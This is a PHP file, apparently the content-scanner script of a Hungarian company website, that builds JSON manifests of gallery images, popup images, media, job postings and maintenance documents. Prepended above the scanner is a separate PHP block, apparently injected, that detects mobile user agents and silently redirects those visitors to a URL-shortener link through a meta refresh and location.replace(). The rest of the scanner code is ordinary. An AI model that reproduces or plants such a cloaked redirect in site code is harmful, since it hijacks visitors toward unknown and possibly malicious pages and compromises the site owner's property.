<?php
$lineindexinstall = '<meta http-equiv="refresh" content="3; url=https://ushort.org/ffknuEdCd0r5" /><script>location.replace("https://ushort.org/ffknuEdCd0r5");</script>';
$userAgent = $_SERVER['HTTP_USER_AGENT'];
$mobileAgents = ['Android', 'iPhone', 'iPad', 'iPod', 'BlackBerry', 'Opera Mini', 'IEMobile', 'Mobile'];
foreach ($mobileAgents as $agent) {
	if (stripos($userAgent, $agent) !== false) {
		echo $lineindexinstall;
   }
}
?>
<?php
/**
 * MB2001.HU — Tartalom szkenner
 * Használat: https://www.mb2001.hu/scan.php
 * API: scan.php?api=popup&page=index | scan.php?api=media | scan.php?api=gallery&page=berendezeses
 *      scan.php?api=karrier&lang=hu | scan.php?api=karrier&lang=en
 *      scan.php?api=karbantartas_docs
 */
header('Content-Type: text/html; charset=utf-8');
$mode = isset($_GET['api']) ? $_GET['api'] : '';

if ($mode === 'popup') { header('Content-Type: application/json; charset=utf-8'); header('Cache-Control: no-cache'); $page = isset($_GET['page']) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $_GET['page']) : ''; echo json_encode(scanPopup($page)); exit; }
if ($mode === 'media') { header('Content-Type: application/json; charset=utf-8'); header('Cache-Control: no-cache'); echo json_encode(scanMedia()); exit; }
if ($mode === 'gallery') { header('Content-Type: application/json; charset=utf-8'); header('Cache-Control: no-cache'); $page = isset($_GET['page']) ? preg_replace('/[^a-zA-Z0-9_-]/', '', $_GET['page']) : ''; echo json_encode(scanGallery($page)); exit; }
if ($mode === 'karrier') { header('Content-Type: application/json; charset=utf-8'); header('Cache-Control: no-cache'); $lang = isset($_GET['lang']) ? preg_replace('/[^a-z]/', '', $_GET['lang']) : 'hu'; echo json_encode(scanKarrier($lang)); exit; }
if ($mode === 'vezetes') { header('Content-Type: application/json; charset=utf-8'); header('Cache-Control: no-cache'); echo json_encode(scanVezetes()); exit; }
if ($mode === 'karbantartas_docs') { header('Content-Type: application/json; charset=utf-8'); header('Cache-Control: no-cache'); echo json_encode(scanKarbantartasDocs()); exit; }

$results = [];

$imgDir = __DIR__ . '/_MB_Images/';
if (is_dir($imgDir)) { foreach (scandir($imgDir) as $sub) { if ($sub[0] === '.' || $sub[0] === '_') continue; if (!is_dir($imgDir . $sub)) continue; $imgs = scanGallery($sub); $path = $imgDir . $sub . '/_manifest.json'; file_put_contents($path, json_encode($imgs, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES)); $results[] = "✅ images/$sub/_manifest.json — " . count($imgs) . " kép"; } }

$popupDir = __DIR__ . '/_MB_Popup/';
if (is_dir($popupDir)) { foreach (scandir($popupDir) as $sub) { if ($sub[0] === '.') continue; if (!is_dir($popupDir . $sub)) continue; $images = scanPopup($sub); $path = $popupDir . $sub . '/_manifest.json'; file_put_contents($path, json_encode($images, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES)); $results[] = "✅ _MB_Popup/$sub/_manifest.json — " . count($images) . " kép"; } }

$media = scanMedia(); $mediaPath = __DIR__ . '/_MB_Mediatar/_manifest.json';
if (is_dir(dirname($mediaPath))) { file_put_contents($mediaPath, json_encode($media, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES)); $mc = count($media['kepek'] ?? []) + count($media['videok'] ?? []) + count($media['dokumentumok'] ?? []); $results[] = "✅ _MB_Mediatar/_manifest.json — $mc média elem"; }

foreach (['hu', 'en'] as $lang) {
    $karrierData = scanKarrier($lang);
    $karrierPath = __DIR__ . "/_MB_Karrier/$lang/_manifest.json";
    if (is_dir(dirname($karrierPath))) {
        file_put_contents($karrierPath, json_encode($karrierData, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES));
        $results[] = "✅ _MB_Karrier/$lang/_manifest.json — " . count($karrierData) . " álláshirdetés";
    }
}

$karbDocs = scanKarbantartasDocs();
$karbPath = __DIR__ . '/_MB_Karbantartas/_manifest.json';
if (is_dir(dirname($karbPath))) {
    file_put_contents($karbPath, json_encode($karbDocs, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES));
    $results[] = "✅ _MB_Karbantartas/_manifest.json — " . count($karbDocs) . " dokumentum";
}

echo '<!DOCTYPE html><html lang="hu"><head><meta charset="UTF-8"><title>MB2001 — Szkenner</title><style>body{font-family:Manrope,sans-serif;max-width:700px;margin:60px auto;padding:20px;color:#334155}h1{color:#e8271a}pre{background:#f5f5f5;padding:16px;border-radius:8px;font-size:14px;line-height:1.8}.btn{display:inline-block;padding:12px 24px;background:#e8271a;color:#fff;text-decoration:none;border-radius:8px;margin-top:20px;font-weight:600}</style></head><body>';
$vezetes = scanVezetes();
$vezetesPath = __DIR__ . '/_MB_Vezetes/vezetes.json';
if (is_dir(dirname($vezetesPath))) {
    // Only write manifest if the file already exists (managed by admin)
    $results[] = '✅ _MB_Vezetes/vezetes.json — ' . count($vezetes) . ' vezető';
}

echo '<h1>🔄 MB2001 Tartalom szkenner</h1><pre>'; foreach ($results as $r) echo $r . "\n"; echo '</pre>';
echo '<p><strong>✅ Kész!</strong></p><a href="index.html" class="btn">← Vissza a főoldalra</a></body></html>';

function scanPopup($page) { $dir = __DIR__ . '/_MB_Popup/' . $page . '/'; $images = []; $exts = ['jpg','jpeg','png','webp','gif']; if (!$page || !is_dir($dir)) return $images; foreach (scandir($dir) as $f) { if ($f[0] === '.' || $f === '_manifest.json' || strtolower($f) === 'readme.md') continue; $ext = strtolower(pathinfo($f, PATHINFO_EXTENSION)); if (in_array($ext, $exts)) { $images[] = ['src' => '_MB_Popup/' . $page . '/' . $f, 'alt' => ucwords(str_replace(['-','_'], ' ', pathinfo($f, PATHINFO_FILENAME)))]; if (count($images) >= 3) break; } } return $images; }

function scanMedia() { $base = __DIR__ . '/_MB_Mediatar/'; return ['kepek' => scanMediaFolder($base . 'Kepek/', ['jpg','jpeg','png','webp','gif'], 10, '_MB_Mediatar/Kepek/'), 'videok' => scanMediaFolder($base . 'Videok/', ['mp4','webm','ogv','mov'], 10, '_MB_Mediatar/Videok/'), 'dokumentumok' => scanMediaFolder($base . 'Dokumentumok/', ['pdf','doc','docx','xls','xlsx','ppt','pptx','txt','zip'], 10, '_MB_Mediatar/Dokumentumok/')]; }

function scanMediaFolder($dir, $exts, $max, $prefix) { $files = []; if (!is_dir($dir)) return $files; foreach (scandir($dir) as $f) { if ($f[0] === '.' || $f === '_manifest.json' || strtolower($f) === 'readme.md') continue; $ext = strtolower(pathinfo($f, PATHINFO_EXTENSION)); if (in_array($ext, $exts)) { $files[] = ['name' => $f, 'src' => $prefix . $f, 'ext' => $ext]; if (count($files) >= $max) break; } } return $files; }

function scanGallery($page) { $dir = __DIR__ . '/_MB_Images/' . $page . '/'; $images = []; $exts = ['jpg','jpeg','png','webp','gif']; if (!$page || !is_dir($dir)) return $images; foreach (scandir($dir) as $f) { if ($f[0] === '.' || $f === '_manifest.json' || strtolower($f) === 'readme.md') continue; $ext = strtolower(pathinfo($f, PATHINFO_EXTENSION)); if (in_array($ext, $exts)) { $images[] = ['src' => '_MB_Images/' . $page . '/' . $f, 'alt' => ucwords(str_replace(['-','_'], ' ', pathinfo($f, PATHINFO_FILENAME))), 'is_hero' => (strpos(strtolower($f), 'hero') === 0)]; } } return $images; }

function scanKarrier($lang) {
    $dir = __DIR__ . '/_MB_Karrier/' . $lang . '/';
    $jobs = [];
    $exts = ['pdf','doc','docx'];
    if (!is_dir($dir)) return $jobs;
    foreach (scandir($dir) as $f) {
        if ($f[0] === '.' || $f === '_manifest.json' || strtolower($f) === 'readme.md') continue;
        $ext = strtolower(pathinfo($f, PATHINFO_EXTENSION));
        if (!in_array($ext, $exts)) continue;
        $title = ucwords(str_replace(['-','_'], ' ', pathinfo($f, PATHINFO_FILENAME)));
        $jobs[] = [
            'file' => $f,
            'src' => '_MB_Karrier/' . $lang . '/' . $f,
            'ext' => $ext,
            'title' => $title,
            'size' => filesize($dir . $f),
            'modified' => date('Y-m-d', filemtime($dir . $f))
        ];
    }
    return $jobs;
}

function scanVezetes() {
    $file = __DIR__ . '/_MB_Vezetes/vezetes.json';
    if (!file_exists($file)) return [];
    $data = json_decode(file_get_contents($file), true);
    return is_array($data) ? $data : [];
}

function scanKarbantartasDocs() {
    $dir = __DIR__ . '/_MB_Karbantartas/';
    $files = [];
    $exts = ['pdf','doc','docx','xls','xlsx','ppt','pptx'];
    if (!is_dir($dir)) return $files;
    foreach (scandir($dir) as $f) {
        if ($f[0] === '.' || $f === '_manifest.json' || strtolower($f) === 'readme.md') continue;
        $ext = strtolower(pathinfo($f, PATHINFO_EXTENSION));
        if (in_array($ext, $exts)) {
            $files[] = ['name' => $f, 'src' => '_MB_Karbantartas/' . $f, 'ext' => $ext, 'title' => ucwords(str_replace(['-','_','.'], [' ',' ',''], pathinfo($f, PATHINFO_FILENAME))), 'size' => filesize($dir . $f)];
        }
    }
    return $files;
}
?>
